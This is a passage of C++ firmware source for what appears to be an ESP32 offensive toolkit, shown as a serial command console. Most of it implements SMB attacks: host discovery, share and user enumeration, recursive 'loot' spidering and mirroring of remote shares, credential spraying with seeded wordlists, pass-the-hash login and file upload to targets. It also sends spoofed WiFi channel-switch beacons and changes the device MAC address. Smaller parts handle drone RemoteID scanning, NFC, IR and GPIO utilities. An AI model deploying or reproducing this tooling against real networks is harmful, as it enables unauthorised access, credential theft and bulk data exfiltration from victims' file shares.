        if (!name.endsWith(".ir")) name += ".ir";
        storage().mkdirs("/evil/ir");
        String path = "/evil/ir/" + name, body; int nlines = 0; uint32_t last = millis();
        Serial.println("ir add: send .ir lines, end with a line 'EOF' (15s idle timeout)");
        while (millis() - last < 15000) {
          if (Serial.available()) {
            String ln = Serial.readStringUntil('\n'); ln.replace("\r", "");
            if (ln == "EOF") break;
            body += ln; body += "\n"; nlines++; last = millis();
          }
        }
        storage().writeText(path.c_str(), body);
        Serial.printf("ir add: wrote %s (%d lines)\n", path.c_str(), nlines);
      }
      else if (cmd == "ir" || cmd.startsWith("ir ")) {   // V1 global IR TX console (ls/add handled above)
        irSerialConsole(cmd);
      }
      // ---- SMB serial console (V1 smb_* -> V2 'smb <sub>'), via smb2v::Smb2 ----
      else if (cmd.startsWith("smb")) {
        String rest = cmd.length() > 3 ? cmd.substring(4) : String(""); rest.trim();
        int sp = rest.indexOf(' ');
        String sub = sp < 0 ? rest : rest.substring(0, sp);
        String args = sp < 0 ? "" : rest.substring(sp + 1); args.trim();
        if (sub == "" || sub == "help") {
          Serial.println("smb: discover | shares <ip> | ls <ip> <sh> [p] | get <ip> <sh> <p> | enum <ip> | spider <ip> <sh> [p] | mirror <ip> <sh> [p] | spray <ip> | report <ip> | write <ip> <sh> <localSD> <remote> | pth <ip> <user> <nthash> | seed [force]");
        } else if (WiFi.status() != WL_CONNECTED) {
          Serial.println("smb: not connected to WiFi");
        } else if (sub == "shares") {
          IPAddress ip;
          if (!ip.fromString(args)) Serial.println("usage: smb shares <ip>");
          else {
            smb2v::Smb2 s;
            if (!s.connect(ip) || !s.negotiate() || !s.authenticate())
              Serial.printf("smb: setup fail (%s)\n", s.lastError.c_str());
            else {
              Serial.printf("smb: auth %s\n", s.authMode_guest ? "guest" : "anon");
              std::vector<String> shares;
              if (smb2v::smbEnumShares(s, shares)) {
                Serial.printf("smb shares: %d\n", (int)shares.size());
                for (auto& sh : shares) Serial.printf("  %s\n", sh.c_str());
              } else Serial.printf("smb: enum shares fail (%s)\n", s.lastError.c_str());
            }
            s.close();
          }
        } else if (sub == "ls") {
          int a1 = args.indexOf(' ');
          String ipS = a1 < 0 ? args : args.substring(0, a1);
          String r2 = a1 < 0 ? "" : args.substring(a1 + 1); r2.trim();
          int a2 = r2.indexOf(' ');
          String share = a2 < 0 ? r2 : r2.substring(0, a2);
          String path = a2 < 0 ? "" : r2.substring(a2 + 1); path.trim();
          IPAddress ip;
          if (!ip.fromString(ipS) || share.length() == 0)
            Serial.println("usage: smb ls <ip> <share> [path]  (path uses \\ separators)");
          else {
            smb2v::Smb2 s;
            if (!s.connect(ip) || !s.negotiate() || !s.authenticate())
              Serial.printf("smb: setup fail (%s)\n", s.lastError.c_str());
            else if (!s.treeConnect(share))
              Serial.printf("smb: tree '%s' fail (%s)\n", share.c_str(), s.lastError.c_str());
            else {
              std::vector<smb2v::SmbEntry> ents;
              if (s.listDir(path, ents)) {
                Serial.printf("smb ls %s\\%s: %d entr(y/ies)\n", ipS.c_str(), share.c_str(), (int)ents.size());
                for (auto& e : ents)
                  Serial.printf("  %c %12llu  %s\n", e.isDir ? 'd' : '-',
                                (unsigned long long)e.size, e.name.c_str());
              } else Serial.printf("smb: listDir fail (%s)\n", s.lastError.c_str());
            }
            s.close();
          }
        } else if (sub == "get") {
          int a1 = args.indexOf(' ');
          String ipS = a1 < 0 ? args : args.substring(0, a1);
          String r2 = a1 < 0 ? "" : args.substring(a1 + 1); r2.trim();
          int a2 = r2.indexOf(' ');
          String share = a2 < 0 ? r2 : r2.substring(0, a2);
          String path = a2 < 0 ? "" : r2.substring(a2 + 1); path.trim();
          IPAddress ip;
          if (!ip.fromString(ipS) || share.length() == 0 || path.length() == 0)
            Serial.println("usage: smb get <ip> <share> <path>  (path uses \\ separators)");
          else {
            smb2v::Smb2 s;
            if (!s.connect(ip) || !s.negotiate() || !s.authenticate())
              Serial.printf("smb: setup fail (%s)\n", s.lastError.c_str());
            else if (!s.treeConnect(share))
              Serial.printf("smb: tree '%s' fail (%s)\n", share.c_str(), s.lastError.c_str());
            else {
              uint8_t fid[16]; uint64_t sz = 0;
              if (!s.create(path, false, fid, &sz))
                Serial.printf("smb: open '%s' fail (%s)\n", path.c_str(), s.lastError.c_str());
              else {
                int bs = path.lastIndexOf('\\'); String base = bs >= 0 ? path.substring(bs + 1) : path;
                String out = "/evil/smb/" + base;
                fs::File f = storage().open(out.c_str(), "w", true);
                if (!f) { Serial.println("smb: SD open failed"); s.closeFid(fid); }
                else {
                  static uint8_t gbuf[1024];
                  uint64_t off = 0; bool ok = true;
                  Serial.printf("smb get: %s (%llu bytes) -> %s\n", path.c_str(),
                                (unsigned long long)sz, out.c_str());
                  while (off < sz) {
                    uint32_t want = (sz - off > sizeof(gbuf)) ? sizeof(gbuf) : (uint32_t)(sz - off);
                    int n = s.readChunk(fid, off, want, gbuf);
                    if (n <= 0) { ok = (n == 0); break; }
                    f.write(gbuf, n); off += n;
                  }
                  f.close(); s.closeFid(fid);
                  Serial.printf("smb get: %s %llu/%llu bytes\n", ok ? "done" : "read error",
                                (unsigned long long)off, (unsigned long long)sz);
                }
              }
            }
            s.close();
          }
        } else if (sub == "enum") {        // V1 smb_enum: SAMR domain policy + users
          IPAddress ip;
          if (!ip.fromString(args)) Serial.println("usage: smb enum <ip>");
          else {
            smb2v::Smb2 s;
            if (!s.connect(ip) || !s.negotiate() || !s.authenticate())
              Serial.printf("smb: setup fail (%s)\n", s.lastError.c_str());
            else {
              smb2v::SamrResults R;
              if (smb2v::smbSamrEnum(s, R, false) && R.ok) {
                Serial.printf("smb enum %s: domain=%s minpwd=%d lockout=%d users=%d\n",
                              args.c_str(), R.domainName.c_str(), R.minPwdLen,
                              R.lockoutThreshold, (int)R.users.size());
                for (auto& u : R.users) Serial.printf("  rid=%u  %s\n", (unsigned)u.first, u.second.c_str());
              } else Serial.printf("smb: samr enum fail (%s)\n", s.lastError.c_str());
            }
            s.close();
          }
        } else if (sub == "spider") {      // V1 smb_spider: recursive loot -> /evil/smb/
          int a1 = args.indexOf(' ');
          String ipS = a1 < 0 ? args : args.substring(0, a1);
          String r2 = a1 < 0 ? "" : args.substring(a1 + 1); r2.trim();
          int a2 = r2.indexOf(' ');
          String share = a2 < 0 ? r2 : r2.substring(0, a2);
          String path = a2 < 0 ? "" : r2.substring(a2 + 1); path.trim();
          IPAddress ip;
          if (!ip.fromString(ipS) || share.length() == 0)
            Serial.println("usage: smb spider <ip> <share> [path]");
          else {
            smb2v::Smb2 s;
            if (!s.connect(ip) || !s.negotiate() || !s.authenticate())
              Serial.printf("smb: setup fail (%s)\n", s.lastError.c_str());
            else if (!s.treeConnect(share))
              Serial.printf("smb: tree '%s' fail (%s)\n", share.c_str(), s.lastError.c_str());
            else {
              String outPath; long loot = 0;
              long n = smb2v::smbSpider(s, *board().display, share, path, &outPath, &loot, nullptr);
              Serial.printf("smb spider %s\\%s: %ld items, %ld loot -> %s\n",
                            ipS.c_str(), share.c_str(), n, loot, outPath.c_str());
            }
            s.close();
          }
        } else if (sub == "discover") {    // V1 smb_discover: identify SMB hosts on the local /24
          IPAddress me = WiFi.localIP();
          if (me == IPAddress(0,0,0,0)) { Serial.println("smb: not connected"); }
          else {
            Serial.printf("smb discover on %d.%d.%d.0/24 ...\n", me[0], me[1], me[2]);
            int found = 0;
            for (int h = 1; h <= 254; h++) {
              IPAddress ip(me[0], me[1], me[2], h);
              if (ip == me) continue;
              String nm = smb2v::smbIdentify(ip);
              if (nm.length()) { Serial.printf("  %s  %s\n", ip.toString().c_str(), nm.c_str()); found++; }
              if (Serial.available()) { while (Serial.available()) Serial.read(); Serial.println("smb discover: aborted"); break; }
            }
            Serial.printf("smb discover: %d host(s)\n", found);
          }
        } else if (sub == "mirror") {      // V1 smb_mirror: recursive download -> /evil/smb/mirror/
          int a1 = args.indexOf(' ');
          String ipS = a1 < 0 ? args : args.substring(0, a1);
          String r2 = a1 < 0 ? "" : args.substring(a1 + 1); r2.trim();
          int a2 = r2.indexOf(' ');
          String share = a2 < 0 ? r2 : r2.substring(0, a2);
          String path = a2 < 0 ? "" : r2.substring(a2 + 1); path.trim();
          IPAddress ip;
          if (!ip.fromString(ipS) || share.length() == 0) Serial.println("usage: smb mirror <ip> <share> [path]");
          else {
            smb2v::Smb2 s;
            if (!s.connect(ip) || !s.negotiate() || !s.authenticate()) Serial.printf("smb: setup fail (%s)\n", s.lastError.c_str());
            else if (!s.treeConnect(share)) Serial.printf("smb: tree '%s' fail (%s)\n", share.c_str(), s.lastError.c_str());
            else {
              String root; long bytesK = 0, skip = 0;
              long n = smb2v::smbMirror(s, *board().display, share, path, 10ULL * 1024 * 1024, &root, &bytesK, &skip);
              Serial.printf("smb mirror: %ld files, %ldKB, %ld skipped -> %s\n", n, bytesK, skip, root.c_str());
            }
            s.close();
          }
        } else if (sub == "seed") {        // V1 smb_seed: seed the 25x40 user/pass wordlists to SD
          bool wu = false, wp = false; int n = smb2v::smbSeedWordlists(args == "force", wu, wp);
          Serial.printf("smb seed: %d combos (users %s, pass %s)\n", n, wu ? "written" : "kept", wp ? "written" : "kept");
        } else if (sub == "spray") {       // V1 smb_spray: credential spray from SD user/pass lists
          IPAddress ip;
          if (!ip.fromString(args)) Serial.println("usage: smb spray <ip>");
          else {
            bool wu, wp; smb2v::smbSeedWordlists(false, wu, wp);   // auto-seed so spray works out-of-the-box
            smb2v::Smb2 s;
            if (!s.connect(ip) || !s.negotiate()) Serial.printf("smb: setup fail (%s)\n", s.lastError.c_str());
            else {
              int tried = 0; String hit;
              bool ok = smb2v::smbSpraySeq(s, *board().display, 5, true, &tried, &hit);
              Serial.printf("smb spray: %d tried, %s\n", tried, ok && hit.length() ? ("HIT " + hit).c_str() : "no valid creds");
            }
            s.close();
          }
        } else if (sub == "report") {      // V1 smb_report: write a host report to /evil/smb/
          IPAddress ip;
          if (!ip.fromString(args)) Serial.println("usage: smb report <ip>");
          else {
            smb2v::Smb2 s;
            if (!s.connect(ip) || !s.negotiate() || !s.authenticate()) Serial.printf("smb: setup fail (%s)\n", s.lastError.c_str());
            else {
              std::vector<String> shares; smb2v::smbEnumShares(s, shares);
              String rp = smb2v::smbWriteReport(s, shares, nullptr);
              Serial.printf("smb report: %s\n", rp.length() ? rp.c_str() : s.lastError.c_str());
            }
            s.close();
          }
        } else if (sub == "write") {       // V1 smb_write: upload a local SD file to a share
          String t[4]; int nt = 0; { String r = args; r.trim();
            while (nt < 4 && r.length()) { int sp2 = r.indexOf(' '); if (sp2 < 0) { t[nt++] = r; break; } t[nt++] = r.substring(0, sp2); r = r.substring(sp2 + 1); r.trim(); } }
          IPAddress ip;
          if (nt < 4 || !ip.fromString(t[0])) Serial.println("usage: smb write <ip> <share> <localSDpath> <remote\\path>");
          else {
            fs::File lf = storage().open(t[2].c_str(), "r", false);
            if (!lf) Serial.printf("smb write: local '%s' not found\n", t[2].c_str());
            else {
              smb2v::Smb2 s;
              if (!s.connect(ip) || !s.negotiate() || !s.authenticate()) Serial.printf("smb: setup fail (%s)\n", s.lastError.c_str());
              else if (!s.treeConnect(t[1])) Serial.printf("smb: tree '%s' fail (%s)\n", t[1].c_str(), s.lastError.c_str());
              else {
                uint8_t fid[16];
                if (!s.createWrite(t[3], fid)) Serial.printf("smb write: create '%s' fail (%s)\n", t[3].c_str(), s.lastError.c_str());
                else {
                  static uint8_t wbuf[1024]; uint64_t off = 0; bool ok = true;
                  while (lf.available()) { int n = lf.read(wbuf, sizeof wbuf); if (n <= 0) break;
                    int w = s.writeChunk(fid, off, wbuf, (uint32_t)n); if (w < 0) { ok = false; break; } off += w; }
                  s.closeFid(fid);
                  Serial.printf("smb write: %s %llu bytes -> %s\\%s\n", ok ? "done" : "error", (unsigned long long)off, t[1].c_str(), t[3].c_str());
                }
              }
              s.close();
            }
            lf.close();
          }
        } else if (sub == "pth") {         // V1 smb_pth: pass-the-hash auth (NT hash, 32 hex)
          String t[3]; int nt = 0; { String r = args; r.trim();
            while (nt < 3 && r.length()) { int sp2 = r.indexOf(' '); if (sp2 < 0) { t[nt++] = r; break; } t[nt++] = r.substring(0, sp2); r = r.substring(sp2 + 1); r.trim(); } }
          IPAddress ip;
          if (nt < 3 || !ip.fromString(t[0])) Serial.println("usage: smb pth <ip> <user> <nthash32hex>");
          else {
            smb2v::Smb2 s;
            if (!s.connect(ip) || !s.negotiate()) Serial.printf("smb: setup fail (%s)\n", s.lastError.c_str());
            else if (!s.authenticateHash(t[1], t[2])) Serial.printf("smb pth: auth fail (%s)\n", s.lastError.c_str());
            else {
              Serial.printf("smb pth: AUTH OK as %s\n", t[1].c_str());
              std::vector<String> shares;
              if (smb2v::smbEnumShares(s, shares)) { Serial.printf("  shares: %d\n", (int)shares.size()); for (auto& sh : shares) Serial.printf("    %s\n", sh.c_str()); }
            }
            s.close();
          }
        } else if (sub == "test") {        // V1 smb_test: negotiate -> auth(guest/anon) -> enum shares -> list roots
          IPAddress ip; String t = args; t.trim();
          bool forceGuest = false;
          int gp = t.indexOf(' ');
          if (gp >= 0) { String mode = t.substring(gp + 1); mode.trim(); mode.toLowerCase(); forceGuest = (mode == "guest"); t = t.substring(0, gp); t.trim(); }
          if (t.length() == 0) Serial.println(F("Usage: smb_test <ip> [guest]"));
          else if (!ip.fromString(t)) Serial.println(F("[SMB] bad ip"));
          else {
            Serial.printf("=== smb_test %s%s ===\n", ip.toString().c_str(), forceGuest ? " (guest)" : "");
            smb2v::Smb2 s;
            bool authed = false;
            // ---- V1 smbSerialConnectAuth ----
            Serial.printf("[SMB] connect %s:445 ... ", ip.toString().c_str());
            if (!s.connect(ip)) { Serial.printf("FAIL (%s)\n", s.lastError.c_str()); }
            else {
              Serial.println("ok");
              Serial.print("[SMB] negotiate ... ");
              if (!s.negotiate()) { Serial.printf("FAIL (%s)\n", s.lastError.c_str()); s.close(); }
              else {
                Serial.println("ok (SMB2)");
                Serial.printf("[SMB] auth %s ... ", forceGuest ? "guest(forced)" : "anon/guest");
                bool ok;
                if (forceGuest) {   // V1 authenticateGuestOnly() (no such method in V2; inline the NTLMv2 guest path)
                  s.sessionId = 0; std::vector<uint8_t> t1; s.ntlmType1(t1);
                  ok = s.sessionSetupWith(t1, true); if (ok) s.authMode_guest = true;
                } else ok = s.authenticate();
                if (!ok) { Serial.printf("FAIL (%s)\n", s.lastError.c_str()); s.close(); }
                else { Serial.printf("ok (%s)\n", s.authMode_guest ? "GUEST" : "ANONYMOUS"); authed = true; }
              }
            }
            if (authed) {
              Serial.print("[SMB] enum shares (srvsvc) ... ");
              std::vector<String> shares;
              if (!smb2v::smbEnumShares(s, shares)) { Serial.printf("FAIL (%s)\n", s.lastError.c_str()); s.close(); }
              else {
                Serial.printf("ok, %d share(s)\n", (int)shares.size());
                for (size_t i = 0; i < shares.size(); i++) Serial.printf("[SMB]  share[%d] = %s\n", (int)i, shares[i].c_str());
                // list the root of each non-admin share
                for (auto& sh : shares) {
                  if (sh.endsWith("$")) { Serial.printf("[SMB]  skip admin share %s\n", sh.c_str()); continue; }
                  Serial.printf("[SMB] tree connect %s ... ", sh.c_str());
                  if (!s.treeConnect(sh)) { Serial.printf("FAIL (%s)\n", s.lastError.c_str()); continue; }
                  Serial.println("ok");
                  std::vector<smb2v::SmbEntry> e;
                  if (!s.listDir("", e)) { Serial.printf("[SMB]  list root FAIL (%s)\n", s.lastError.c_str()); }
                  else { Serial.printf("[SMB]  %s\\ : %d entr(y/ies)\n", sh.c_str(), (int)e.size());
                    for (auto& en : e) Serial.printf("[SMB]    %s %-28s %llu\n", en.isDir ? "<DIR>" : "     ", en.name.c_str(), (unsigned long long)en.size); }
                  s.treeDisconnect();
                }
                s.close();
                Serial.println("=== smb_test done ===");
              }
            }
          }
        } else if (sub == "login") {       // V1 smb_login: credentialed user+password login + optional ls
          String a = args; a.trim();
          // split into tokens: ip share user pass [path]
          std::vector<String> parts; { int st = 0; for (int i = 0; i <= (int)a.length(); i++) { if (i == (int)a.length() || a[i] == ' ') { if (i > st) parts.push_back(a.substring(st, i)); st = i + 1; } } }
          if (parts.size() < 4) Serial.println(F("Usage: smb_login <ip> <share> <user> <pass> [path]"));
          else {
            IPAddress ip;
            if (!ip.fromString(parts[0])) Serial.println(F("[SMB] bad ip"));
            else {
              String share = parts[1], user = parts[2], pass = parts[3];
              String path = parts.size() >= 5 ? parts[4] : "";
              smb2v::Smb2 s;
              Serial.printf("[SMB] connect %s:445 ... ", ip.toString().c_str());
              if (!s.connect(ip)) { Serial.printf("FAIL (%s)\n", s.lastError.c_str()); }
              else {
                Serial.println("ok");
                if (!s.negotiate()) { Serial.printf("[SMB] negotiate FAIL (%s)\n", s.lastError.c_str()); s.close(); }
                else {
                  Serial.printf("[SMB] login as '%s' ... ", user.c_str());
                  if (!s.authenticateUser(user, pass)) { Serial.printf("FAIL (%s)\n", s.lastError.c_str()); s.close(); }
                  else {
                    Serial.println("ok");
                    Serial.printf("[SMB] tree connect %s ... ", share.c_str());
                    if (!s.treeConnect(share)) { Serial.printf("FAIL (%s)\n", s.lastError.c_str()); s.close(); }
                    else {
                      Serial.println("ok");
                      std::vector<smb2v::SmbEntry> e;
                      if (!s.listDir(path, e)) { Serial.printf("[SMB] list FAIL (%s)\n", s.lastError.c_str()); }
                      else { Serial.printf("[SMB] %s\\%s : %d entr(y/ies)\n", share.c_str(), path.c_str(), (int)e.size());
                        for (auto& en : e) Serial.printf("[SMB]   %s %-28s %llu\n", en.isDir ? "<DIR>" : "     ", en.name.c_str(), (unsigned long long)en.size); }
                      s.treeDisconnect(); s.close();
                      Serial.println("=== smb_login done ===");
                    }
                  }
                }
              }
            }
          }
        } else Serial.println("smb: unknown; try 'smb help'");
      }
      // ---- NFC headless HF console (V1 nfc <sub>): search / raw / reg / field ----
      else if (cmd == "nfc" || cmd.startsWith("nfc ")) {
        nfcSerialConsole(cmd.length() > 4 ? cmd.substring(4) : String(""));
      }
      else if (cmd == "st25" || cmd.startsWith("st25 ")) {
        st25SerialConsole(cmd.length() > 5 ? cmd.substring(5) : String(""));
      }
      else if (cmd == "chameleon" || cmd.startsWith("chameleon ")) {
        chameleonSerialConsole(cmd.length() > 9 ? cmd.substring(10) : String(""));
      }
      // ---- Drone RemoteID serial console (V1 drone <sub>), via drone_detail -----
      else if (cmd.startsWith("drone")) {
        using namespace drone_detail;
        String rest = cmd.length() > 5 ? cmd.substring(6) : String(""); rest.trim();
        int sp = rest.indexOf(' ');
        String sub = sp < 0 ? rest : rest.substring(0, sp);
        String arg = sp < 0 ? "" : rest.substring(sp + 1); arg.trim();
        auto printList = []() {
          Serial.printf("%d drones:\n", g_dr_count);
          for (int i = 0; i < g_dr_count; i++) { DroneRec& d = g_dr[i];
            Serial.printf("  [%c] %s  ", d.src ? 'B' : 'W', (d.has_id && d.id[0]) ? d.id : "?");
            if (d.has_loc) Serial.printf("%.6f,%.6f ", d.lat, d.lon);
            Serial.printf("%ddBm %02X:%02X:%02X:%02X:%02X:%02X\n", d.rssi,
                          d.mac[0],d.mac[1],d.mac[2],d.mac[3],d.mac[4],d.mac[5]); }
        };
        if (sub == "" || sub == "help") {
          Serial.println("drone wifi [secs] | drone ble [secs] | drone list");
        } else if (sub == "list") {
          printList();
        } else if (sub == "wifi") {
          uint32_t secs = arg.toInt(); if (!secs) secs = 15;
          if (!dr_alloc()) Serial.println("drone: alloc fail");
          else {
            WiFi.mode(WIFI_STA); WiFi.disconnect();
            esp_wifi_set_promiscuous(false);
            esp_wifi_set_promiscuous_rx_cb(&wifi_cb);
            esp_wifi_set_promiscuous(true); g_wifi_active = true;
            static const uint8_t chs[] = {6,1,11,3,8}; int ci = 0;
            esp_wifi_set_channel(chs[0], WIFI_SECOND_CHAN_NONE);
            Serial.printf("drone wifi: scanning %lus...\n", (unsigned long)secs);
            uint32_t t0 = millis(), hop = millis();
            while (millis() - t0 < secs * 1000) {
              if (millis() - hop > 350) { hop = millis(); ci = (ci + 1) % 5;
                esp_wifi_set_channel(chs[ci], WIFI_SECOND_CHAN_NONE); }
              delay(20);
            }
            g_wifi_active = false; esp_wifi_set_promiscuous(false);
            esp_wifi_set_promiscuous_rx_cb(NULL);
            printList(); dr_free();
          }
        } else if (sub == "ble") {
#ifdef EVIL_BLE_DISABLED
          Serial.println("drone ble: unavailable on this board (BLE/BT gated out to fit IRAM)");
#else
          uint32_t secs = arg.toInt(); if (!secs) secs = 15;
          if (!dr_alloc()) Serial.println("drone: alloc fail");
          else {
            static DroneBLECB cb;
#if defined(BOARD_TAB5)
            // Tab5: no native BLE on the P4; the RemoteID scan runs on the C6 (same callback).
            C6BLE::setScanCallbacks(&cb);
            C6BLE::scanStart(false, 100, 99);
            Serial.printf("drone ble: scanning %lus (C6)...\n", (unsigned long)secs);
            uint32_t t0 = millis(); while (millis() - t0 < secs * 1000) delay(50);
            C6BLE::scanStop(); C6BLE::setScanCallbacks(nullptr);
#else
            if (!BLEDevice::getInitialized()) BLEDevice::init("");
            BLEScan* bs = BLEDevice::getScan();
            bs->setAdvertisedDeviceCallbacks(&cb, true);
            bs->setActiveScan(false); bs->setInterval(100); bs->setWindow(99);
            bs->start(0, nullptr, false);
            Serial.printf("drone ble: scanning %lus...\n", (unsigned long)secs);
            uint32_t t0 = millis(); while (millis() - t0 < secs * 1000) delay(50);
            bs->stop(); bs->setAdvertisedDeviceCallbacks(nullptr); bs->clearResults();
#endif
            printList(); dr_free();
          }
#endif
        } else Serial.println("drone: unknown; try 'drone help'");
      }
      // ---- CSA serial console (V1 'csa <bssid> <ch> [ssid]'), standalone --------
      else if (cmd.startsWith("csa")) {
        String a = cmd.length() > 3 ? cmd.substring(4) : String(""); a.trim();
        if (a == "" || a == "help") {
          Serial.println("csa <bssid> <ch> [ssid]  (spoofed CSA beacon, runs ~5s)");
        } else {
          int sp = a.indexOf(' ');
          if (sp < 0) Serial.println("usage: csa <bssid> <ch> [ssid]");
          else {
            String bs = a.substring(0, sp); String r = a.substring(sp + 1); r.trim();
            int sp2 = r.indexOf(' ');
            String chs = sp2 < 0 ? r : r.substring(0, sp2);
            String ssid = sp2 < 0 ? String("test") : r.substring(sp2 + 1);
            uint8_t bssid[6]; int b[6];
            if (sscanf(bs.c_str(), "%x:%x:%x:%x:%x:%x", &b[0],&b[1],&b[2],&b[3],&b[4],&b[5]) != 6)
              Serial.println("bad bssid");
            else {
              for (int i = 0; i < 6; i++) bssid[i] = (uint8_t)b[i];
              uint8_t ch = (uint8_t)chs.toInt(); if (!ch) ch = 1;
              uint8_t newch = (ch <= 6) ? (uint8_t)(ch + 5) : (uint8_t)(ch - 5);
              uint8_t frame[128]; int flen = kCsaBuildBeacon(frame, bssid, ssid.c_str(), ch, newch);
              WiFi.mode(WIFI_STA); WiFi.disconnect();
              esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
              uint32_t t0 = millis(), sent = 0;
              while (millis() - t0 < 5000) {
                for (int k = 0; k < 8; k++) { kCsaStamp(frame);
                  esp_wifi_80211_tx(WIFI_IF_STA, frame, flen, false); sent++; }
                delay(5);
              }
              Serial.printf("csa: %lu beacons ch%d->%d on %s\n",
                            (unsigned long)sent, ch, newch, ssid.c_str());
            }
          }
        }
      }
      // ===== V1 serial-API parity: self-contained utility / query commands =====
      else if (cmd == "json on")  { s_jsonOut = true;  Serial.println(F("JSON on")); }
      else if (cmd == "json off") { s_jsonOut = false; Serial.println(F("JSON off")); }
      else if (cmd.startsWith("set_mac ")) {    // V1 setDeviceMacAddress
        String v = cmd.substring(8); v.trim(); int m[6];
        if (sscanf(v.c_str(), "%x:%x:%x:%x:%x:%x", &m[0],&m[1],&m[2],&m[3],&m[4],&m[5]) == 6) {
          uint8_t mac[6]; for (int i = 0; i < 6; i++) mac[i] = (uint8_t)m[i];
          mac[0] &= 0xFE;   // ESP32 requires a unicast MAC
          esp_err_t es = esp_wifi_set_mac(WIFI_IF_STA, mac);   // set BOTH ifaces (STA = scan/deauth, AP = portals)
          esp_err_t ea = esp_wifi_set_mac(WIFI_IF_AP,  mac);
          if (es == ESP_OK || ea == ESP_OK) Serial.printf("MAC set: %s (STA=%d AP=%d)\n", v.c_str(), (int)es, (int)ea);
          else Serial.printf("set_mac failed (STA=%d AP=%d; WiFi must be up)\n", (int)es, (int)ea);
        } else Serial.println(F("Invalid MAC (XX:XX:XX:XX:XX:XX)"));
      }
      else if (cmd == "led off") { boardLedOff(); Serial.println(F("led off")); }
      else if (cmd.startsWith("led ")) {        // V1: led <r> <g> <b> | led off
        String a = cmd.substring(4); a.trim(); if (a.startsWith("all ")) a = a.substring(4);
        int p1 = a.indexOf(' '), p2 = a.indexOf(' ', p1 + 1);
        if (p1 < 0 || p2 < 0) Serial.println(F("Usage: led <r> <g> <b> | led off"));
        else { int r = a.substring(0, p1).toInt(), g = a.substring(p1 + 1, p2).toInt(), b = a.substring(p2 + 1).toInt();
          boardLed((uint8_t)r, (uint8_t)g, (uint8_t)b); Serial.printf("led %d %d %d ok\n", r, g, b); }
      }
      else if (cmd.startsWith("brightness set ")) {   // V1: 0-255 (boardSetBrightness wants 0-100)
        int b = cmd.substring(15).toInt(); if (b < 0) b = 0; if (b > 255) b = 255;
        boardSetBrightness(b * 100 / 255); Serial.printf("Brightness: %d\n", b);
      }
      else if (cmd.startsWith("gpio ")) {       // V1 Grove G1=1/G2=2 only
        String a = cmd.substring(5); a.trim(); int s1 = a.indexOf(' ');
        String sub = (s1 < 0) ? a : a.substring(0, s1); String ar = (s1 < 0) ? String("") : a.substring(s1 + 1); ar.trim();
        if (sub == "mode") { int s2 = ar.indexOf(' '); int pin = ar.substring(0, s2).toInt(); String m = ar.substring(s2 + 1); m.trim();
          if (pin != 1 && pin != 2) Serial.printf("Error: pin %d reserved (use 1 or 2)\n", pin);
          else if (m == "in") { pinMode(pin, INPUT); Serial.printf("gpio mode %d=in ok\n", pin); }
          else if (m == "out") { pinMode(pin, OUTPUT); Serial.printf("gpio mode %d=out ok\n", pin); }
          else if (m == "pullup") { pinMode(pin, INPUT_PULLUP); Serial.printf("gpio mode %d=pullup ok\n", pin); }
          else if (m == "pulldown") { pinMode(pin, INPUT_PULLDOWN); Serial.printf("gpio mode %d=pulldown ok\n", pin); }
          else Serial.println(F("mode: in|out|pullup|pulldown")); }
        else if (sub == "read") { int pin = ar.toInt(); if (pin != 1 && pin != 2) Serial.printf("Error: pin %d reserved\n", pin);
          else { int v = digitalRead(pin); if (s_jsonOut) Serial.printf("{\"pin\":%d,\"value\":%d}\n", pin, v); else Serial.printf("gpio read %d=%d\n", pin, v); } }
        else if (sub == "write") { int s2 = ar.indexOf(' '); int pin = ar.substring(0, s2).toInt(); int v = ar.substring(s2 + 1).toInt() ? 1 : 0;
          if (pin != 1 && pin != 2) Serial.printf("Error: pin %d reserved\n", pin);
          else { digitalWrite(pin, v); Serial.printf("gpio write %d=%d ok\n", pin, v); } }
        else Serial.println(F("Usage: gpio <mode|read|write> ..."));
      }
      else if (cmd.startsWith("adc ")) { int pin = cmd.substring(4).toInt();
        if (pin != 1 && pin != 2) Serial.printf("Error: pin %d reserved\n", pin);
        else { int raw = analogRead(pin); int mv = (int)((uint32_t)raw * 3300 / 4095);
          if (s_jsonOut) Serial.printf("{\"pin\":%d,\"raw\":%d,\"mv\":%d}\n", pin, raw, mv); else Serial.printf("adc %d=%d (%d mV)\n", pin, raw, mv); }
      }
      else if (cmd.startsWith("pwm ")) { String a = cmd.substring(4); a.trim(); int s1 = a.indexOf(' ');
        if (s1 < 0) Serial.println(F("Usage: pwm <pin> <duty0-255|off> [freq]"));
        else { int pin = a.substring(0, s1).toInt(); String rest = a.substring(s1 + 1); rest.trim();
          if (pin != 1 && pin != 2) Serial.printf("Error: pin %d reserved\n", pin);
          else if (rest == "off") { ledcDetach(pin); pinMode(pin, INPUT); Serial.printf("pwm %d off\n", pin); }
          else { int s2 = rest.indexOf(' '); int duty = (s2 < 0 ? rest : rest.substring(0, s2)).toInt();
            int freq = (s2 < 0) ? 5000 : rest.substring(s2 + 1).toInt(); if (freq <= 0) freq = 5000;
            if (duty < 0) duty = 0; if (duty > 255) duty = 255;
            ledcAttach(pin, freq, 8); ledcWrite(pin, duty); Serial.printf("pwm %d duty=%d freq=%d ok\n", pin, duty, freq); } }
      }
      else if (cmd == "sd" || cmd.startsWith("sd ")) {   // V1 sdSerialCmd (ino:11759), byte-faithful
        String a = (cmd.length() > 3) ? cmd.substring(3) : String(""); a.trim();
        if (a.length() == 0 || a == "help") {
          Serial.println(F("sd commands:"));
          Serial.println(F("  sd ls [path]            list a directory (default /)"));
          Serial.println(F("  sd cat <file>           print a file"));
          Serial.println(F("  sd append <file> <text> add a line to a file"));
          Serial.println(F("  sd write <file> <text>  overwrite a file with one line"));
          Serial.println(F("  sd rm <file>            delete a file"));
          Serial.println(F("  sd mkdir <path>         create a directory"));
          Serial.println(F("  sd rmdir <path>         remove a directory"));
          Serial.println(F("ex: sd append /evil/KarmaList.txt Freebox-XYZ"));
        } else {
          int sp = a.indexOf(' ');
          String sub  = (sp < 0) ? a : a.substring(0, sp);
          String rest = (sp < 0) ? String("") : a.substring(sp + 1); rest.trim();
          if (sub == "ls") {
            String path = rest.length() ? rest : String("/");
            File dir = SD.open(path);
            if (!dir) Serial.println("ls: cannot open " + path);
            else if (!dir.isDirectory()) { Serial.println(path + " is a file (" + String(dir.size()) + " B)"); dir.close(); }
            else { Serial.println("Listing " + path + ":"); File e = dir.openNextFile();
              while (e) { Serial.printf("  %-3s %-30s %u\n", e.isDirectory() ? "DIR" : "", e.name(), (unsigned)e.size()); e.close(); e = dir.openNextFile(); }
              dir.close(); }
          } else if (sub == "cat") {
